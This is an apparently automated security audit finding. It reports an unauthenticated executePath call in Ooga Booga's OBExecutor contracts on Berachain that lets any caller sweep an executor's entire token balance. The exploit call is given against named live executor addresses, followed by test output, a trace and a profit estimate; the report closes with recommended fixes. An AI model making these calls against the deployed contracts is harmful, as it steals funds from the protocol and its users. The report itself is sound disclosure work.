# Ooga Booga — unauthenticated OBExecutor.executePath sweeps executor token balances

- **Campaign:** `remaining-defi-categories` (Phase 6, Wave 32, Agent 3)
- **Target:** Ooga Booga (`ooga-booga`, queue rank 1554, DEX Aggregator / `aggregators`)
- **Chain:** Berachain (chain ID 80094)
- **Verdict:** **EXTRACTABLE — HIGH** (proven against deployed OBExecutor bytecode on a pinned fork)
- **Pinned block:** Berachain `30694844` (timestamp `1798404404`, 2026-12-27 20:46:44 UTC)
- **PoC:** `research/campaigns/remaining-defi-categories/waves/wave_32/work/ooga-booga/fuzz/test/OogaExecutorDrain.t.sol`
- **CI evidence:** GitHub Actions run `52177683527` (`poc6`), artifacts under `research/campaigns/remaining-defi-categories/waves/wave_32/work/ooga-booga/ci-artifacts/run-52177683527/`

## 1. Deployment and discovery summary

DefiLlama's `aggregators/oogabooga` adapter lists `OBROUTER` and `OBEXECUTOR_FEE_MODULE` on Berachain (80094), HyperEVM (999), Monad (143), and Botanix (3637). Full discovery enumerated the Berachain deployment family from its deployer `0xB009A55E7181fEe7f02BA80b85F0891945262351` (EIP-7702-delegated EOA; `owner()` of the routers) through Etherscan V2 and on-chain traces:

- **52 contracts created by B009** on Berachain: 50 through the Arachnid CREATE2 proxy `0x4e59b44847b379578588920ca78fbf26c0b4956c` and 2 by direct CREATE. Runtime code hashes cluster into 51 clusters.
- **24 OBExecutors** identified by the `executePath(bytes)` selector `0x3e9a2161` across the family (excluding OBRouter, which embeds the same selector in order to call its selected executor).
- Separate token/staking deploys: OOGA `0x009af46Df68DB0E76BFe9EA35663f6Ed17877956` (deployer `0x259d…`, CREATE2), bOOGA `0xFa663E26B34EC3A45f5e1d3484CFBF3cF10f42af` and deprecated OogaRewards `0x74289002D52e767B7528B82450ba56dC6Aa37fcd` (deployer `0x3285…`, direct CREATE). Ooga Bucks on Arbitrum is a separate loyalty product and is excluded.
- HyperEVM: OBRouter `0x5fbd1B5AA82d09359C05428647871fe9aDd3F411`, fee module `0x53A8EC5a42106FC8B2AB1468c3DA363F1bA49266`, executor `0x474BbbE5108930472e7D4b9F6A2ce5f81FeF6456`.
- Monad: OBRouter `0x5fbd1B5AA82d09359C05428647871fe9aDd3F411`, fee module `0x8577D77C67A77E5C55592Ede1fa117306E7C0757`.
- Botanix is decommissioned/unreachable on every endpoint tried (`rpc.botanixlabs.com` HTTP 522, `botanixscan.io` TLS failure, `api.botanixscan.io` DNS NXDOMAIN, `botanix-rpc.publicnode.com` HTTP 404, `botanix.drpc.org` chain unavailable on free plan; TVL $0) and is excluded as a dead chain.

Key Berachain roles (all created by B009):

| Role | Address | Runtime size | Notes |
|---|---|---:|---|
| OBROUTER | `0xFd88aD4849BA0F729D6fF4bC27Ff948Ab1Ac3dE7` | 6,385 B | Verified source (solc 0.8.27), owner `0xB009…`, paused false |
| FeeVault | `0x37b987e10215E55fcdF2bC78f50F98ab2166c642` | 3,478 B | withdraw/withdrawBatch `onlyApproved` |
| FeeConverter | `0xd5640f3c730913abdf1b317e7294505ad46a66a6` | 7,876 B | `onlyApproved`; approved caller `0xef7f…` EOA |
| FeeConverter | `0x4f2e0558d148ca8a752bf4e1bdf262e5394d4b98` | 3,565 B | direct CREATE; `onlyApproved`; caller `0x8fd6…` EOA |
| Fee modules | `0xF83ECD5511cf190764Be32D2F9eCeD57a8676cdc`, `0xCE33Ec5E1BA85EB9485dDB2DF3610186cA3b6a35` | 1,719 / 2,665 B | adapter-listed |
| Helpers | `0x8c406488c41001765a3faabeb10a68dbc8264cab`, `0xe9a6…`, `0xf862…` | 20,021 / 23,944 / 5,879 B | legacy/new helper libraries |
| OBExecutors | 24 contracts | 15,621–24,260 B | include the five exploitable executors below |

Router/vault/converter/fee-module access control was checked: OBRouter's `transferRouterFunds` and FeeVault/FeeConverter withdrawals are gated by owner/`onlyApproved`; approved EOAs are fixed (no permissionless acquisition). No unprivileged router/vault drain was found; the extraction is the direct OBExecutor path below.

The Ooga docs explicitly state: *“OBExecutor is ephemeral and may change often… it is also not recommended to call OBExecutor directly.”* The Zellic audit of OBRouter explicitly lists **OBExecutor contract** as a non-goal/out-of-scope area, so the vulnerable executor logic was never audited.

## 2. Root cause

OBExecutor bytecode is not verified and not present in `0xoogabooga/oogabooga-router` (which contains only OBRouter and interfaces); its behavior was recovered from Heimdall decompilation, a Foundry call trace, and direct calls against deployed bytecode.

`executePath(bytes)` (selector `0x3e9a2161`) has **no caller authentication** and **no minimum path-length/command-count validation**. The path decoder accepts a 20-byte value — `abi.encodePacked(token)` — as a complete path definition. In that case:

1. The decoder treats the 20-byte header as the output token and decodes **zero swap commands**.
2. With no commands, execution falls through to the final output sweep.
3. The executor calls `token.balanceOf(address(this))` and `token.transfer(msg.sender, fullBalance)`.
4. It also invokes the fee module's `logFee(token, 0, 0, …)` with zero fee amounts; that call does not block the transfer.

In short, the path length/command state is not coupled to the output-token/final-sweep state: a too-short path is accepted as a zero-command route, and the final sweep pays the executor's entire token balance to whatever caller supplied the path.

The call succeeds with a caller-supplied path of exactly the token address; no router involvement, signature, approval, or input token is required.

## 3. Exploit path

One unprivileged transaction per token (or batched calls) on Berachain:

1. Choose a live OBExecutor and an ERC-20 token it holds.
2. Call `OBExecutor.executePath(abi.encodePacked(token))`, selector `0x3e9a2161`.
   - Example: `0x062a2b0eea575f659a1aaf18c1df5d93e0528245.executePath(0x850cdf416668210ed0c36bfff5d21921c7ada3b8)` (path = 20-byte rswETH address).
3. The executor calls `rswETH.balanceOf(executor)` then `rswETH.transfer(msg.sender, balance)`.
4. Caller receives the executor's full token balance; executor balance becomes zero.

The same call works on the current API-returned executor `0x27f66ba3fda600239f48526bb26a1f8d5700ccf7` and on older executors `0x12622dae…`, `0x8430e357…`, `0x41574499…` for their respective token balances.

## 4. Before / after state at pinned block (Berachain `30694844`)

All balances were verified on-chain at the pinned block and drained in the CI fork run. Berascan token snapshots (2026-12-27) supply USD prices.

| Executor | Token | Before (atomic) | Before (UI) | Value | After | Attacker gain | Gas |
|---|---|---:|---:|---:|---:|---:|---:|
| `0x062a2b0eea575f659a1aaf18c1df5d93e0528245` | rswETH `0x850cdf416668210ed0c36bfff5d21921c7ada3b8` | `25967953823087152` | `0.025967953823087152` (18d) | ~$44.6745 | `0` | `25967953823087152` wei | 85,349 |
| `0x12622dae56ec7a25f6cfeb96db88651c5bf7861d` | pumpBTC.bera `0x1fcca65fb6ae3b2758b9b2b394cb227eae404e1e` | `26245` | `0.00026245` (8d) | ~$15.1620 | `0` | `26245` units | 168,538 (both pumpBTC calls) |
| `0x8430e3574eeb85b39b053b4022cfa27f951f48c7` | pumpBTC.bera `0x1fcca65fb6ae3b2758b9b2b394cb227eae404e1e` | `26204` | `0.00026204` (8d) | ~$15.1383 | `0` | `26204` units | (included above) |
| `0x27f66ba3fda600239f48526bb26a1f8d5700ccf7` | MIM `0x5b82028cfc477c4e7dda7ff33d59a23fa7be002a` | `2893086551059724048` | `2.893086551059724048` (18d) | ~$0.0463 | `0` | `2893086551059724048` wei | 211,782 (MIM+EUL) |
| `0x27f66ba3fda600239f48526bb26a1f8d5700ccf7` | EUL `0xeb9b5f4eb023ae754ff59a04c9c038d58606dac6` | `5955807349986802` | `0.005955807349986802` (18d) | ~$0.0042 | `0` | `5955807349986802` wei | (included above) |
| `0x415744995e9d35a00189c216c37546e9139f5c2c` | LBTC `0xecac9c5f704e954931349da37f60e39f515c11c1` | `56` | `0.00000056` (8d) | ~$0.0279 | `0` | `56` units | 112,946 |

Total token gain: `25,967,953,823,087,152` wei rswETH, `52,449` units pumpBTC.bera (8d), `2,893,086,551,059,724,048` wei MIM, `5,955,807,349,986,802` wei EUL, `56` units LBTC.

CI run output (`ooga_poc.log`):

```text
[PASS] testDrainCurrentExecutorDust() (gas: 211782)
[PASS] testDrainLBTCFromOldExecutor() (gas: 112946)
[PASS] testDrainPumpBTCFromOldExecutors() (gas: 168538)
[PASS] testDrainRswETHFromOldExecutor() (gas: 85349)
[PASS] testFuzz_AnyCallerDrainsRswETH(uint8) (runs: 1000, μ: 83040, ~: 83040)
[PASS] testNegativeControlNoExecutorBalance() (gas: 48986)
Suite result: ok. 6 passed; 0 failed; 0 skipped
```

The local trace (`evidence/trace_rsweth.txt`) shows the exact mechanism:

```text
0x062a2B0eeA575f659a1aaf18c1DF5D93E0528245::executePath(0x850cdf416668210ed0c36bfff5d21921c7ada3b8)
  ├─ 0x850CDF...::balanceOf(0x062a2B... ) → 25967953823087152
  ├─ 0x850CDF...::transfer(caller, 25967953823087152) → true
  └─ 0xF83ECD...::logFee(rswETH, 0, 0, ..., ...)
```

## 5. Economics

Prices used (Berascan token pages, 2026-12-27): rswETH `$1,720.37`, pumpBTC.bera `$57,771.00`, MIM `$0.016`, EUL `$0.7102`, LBTC `$49,820.00`.

- rswETH: `0.025967953823087152 × $1,720.37 = $44.674489`
- pumpBTC.bera: `(0.00026245 + 0.00026204) × $57,771 = $30.300312`
- MIM: `2.893086551059724048 × $0.016 = $0.046289`
- EUL: `0.005955807349986802 × $0.7102 = $0.004230`
- LBTC: `56 / 1e8 × $49,820 = 0.00000056 × $49,820 = $0.027899`
- **Gross ≈ $75.0532**

Gas: the six drains used `578,615` gas total. At observed Berachain gas price `2 gwei`, gas cost = `0.00115723 BERA`, negligible relative to $75 (well under $0.01 at plausible BERA prices). No flash loan, slippage, capital lockup, or user signature is needed: only gas. **Net positive ≈ $75.05.**

This value is limited to residual balances currently sitting in these executors. The bug applies to **any ERC-20 token** any old/current OBExecutor holds; if new residuals arise (failed swaps, refunds, future route tokens), any caller can sweep them immediately, so the live risk is larger than the pinned snapshot’s $75. Router/vault/helper balances (e.g., OBRouter holds ~0.019 WETH) are not reachable through this entrypoint because those contracts are separately gated.

## 6. Reproduction

- Foundry fork test: `research/campaigns/remaining-defi-categories/waves/wave_32/work/ooga-booga/fuzz/test/OogaExecutorDrain.t.sol`
  - Fork: Berachain `30694844`; uses deployed addresses directly (no model contract).
  - `testDrainRswETHFromOldExecutor` — one call to `0x062a…`; asserts exact 25,967,953,823,087,152 wei transfer and executor zero.
  - `testDrainPumpBTCFromOldExecutors` — drains both pumpBTC executors; asserts 26,245 + 26,204 units received.
  - `testDrainCurrentExecutorDust` — drains MIM and EUL from `0x27f66…`.
  - `testDrainLBTCFromOldExecutor` — drains 56 LBTC units from `0x4157…`.
  - `testFuzz_AnyCallerDrainsRswETH(uint8)` — 1,000 runs over 8 fresh caller EOAs; arbitrary caller receives full executor balance.
  - `testNegativeControlNoExecutorBalance` — calling with zero-balance WBERA succeeds, moves nothing, leaves rswETH balance unchanged.
- CI command:
  `bash ci/ci_heavy.sh --wave 32 --slug ooga-booga --job poc6 --timeout 25 --command 'cd fuzz && forge test --match-contract OogaExecutorDrainTest -vv --fuzz-runs 1000 | tee ../ci-output/ooga_poc.log'`
  - Successful run ID `52177683527`; log: `work/ooga-booga/ci-artifacts/run-52177683527/audit-ci-w32-ooga-booga-poc6/ci-output/ooga_poc.log`.
- Evidence: `work/ooga-booga/evidence/exploit_value.json`, `executor_selector_scan.json`, `deployment.json`, `deployment_lineage.json`, `trace_rsweth.txt`, `ooga_docs_obexecutor_excerpt.txt`, `zellic_obexecutor_exclusion_excerpt.txt`.
- Read-only constraint: all proof ran on a local/CI fork; no mainnet broadcast was made.

Earlier CI attempts (`poc`–`poc4`) failed on un-checksummed Solidity address literals and, after that, shared RPC 429s while fuzzing arbitrary address storage; the final harness uses checksummed literals, DRPC fallback, and a bounded 8-actor fuzz address set. Only the successful final run `52177683527` is used as evidence.

## 7. Risk, impact and fix

- **Impact:** any unprivileged account can steal the complete ERC-20 balance of any live OBExecutor by submitting a 20-byte token-only `executePath` call. Current proven extraction is ~$75 across five executors; every historical/future OBExecutor holding any token is exposed. No user approval or signature is needed.
- **Fix:** add authentication to `executePath` so only the router (or an explicitly approved caller/route) can call it; enforce minimum path length and validate the command count and output token/recipient; never default a too-short path to a final sweep; verify the path's recipient/output-receiver is bound to the router's intended swap; sweep/disable legacy executors (`0x062a…`, `0x12622…`, `0x8430…`, `0x4157…`, etc.) and route all new swaps to a patched executor; audit OBExecutor (it was explicitly excluded from the Zellic audit). Users/protocol should also sweep residual tokens from old executors before an attacker does.
